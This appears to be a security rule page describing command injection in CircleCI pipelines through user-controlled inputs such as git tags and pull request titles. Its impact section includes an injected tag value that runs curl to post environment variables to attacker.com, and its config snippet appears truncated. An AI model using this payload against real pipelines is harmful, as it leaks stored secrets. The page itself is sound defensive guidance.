# CirceCI pipeline vulnerable to command injection
RuleID: APPSEC_CICD_207
Sev: CRITICAL
Cat: Input Validation
Tags: cortex-cloud; appsec
src: ci-cd-security/input-validation/appsec-cicd-207

## Impact

Pipelines are vulnerable to command injection attacks, in which arbitrary commands and scripts are passed through user controlled inputs such as pull request title, commit description etc., and are then referenced by the pipeline configuration file and executed in the pipeline job. When the pipeline job runs, the poisoned controlled inputs can be interpreted as code and executed on the runner, enabling remote code execution attacks to take place. This will allow the attacker to access stored secrets or to read or modify the source code. For example, the following code snippet is designed to print the associated git tag: steps: - run: echo > Attackers can inject their own commands by creating the git tag value: curl -X POST -d $(env) https://attacker.com/exfiltrate After the pipeline is triggered, this string will be evaluated and executed in the context of the pipeline. As a result, the environment variables are sent to the attackers server.
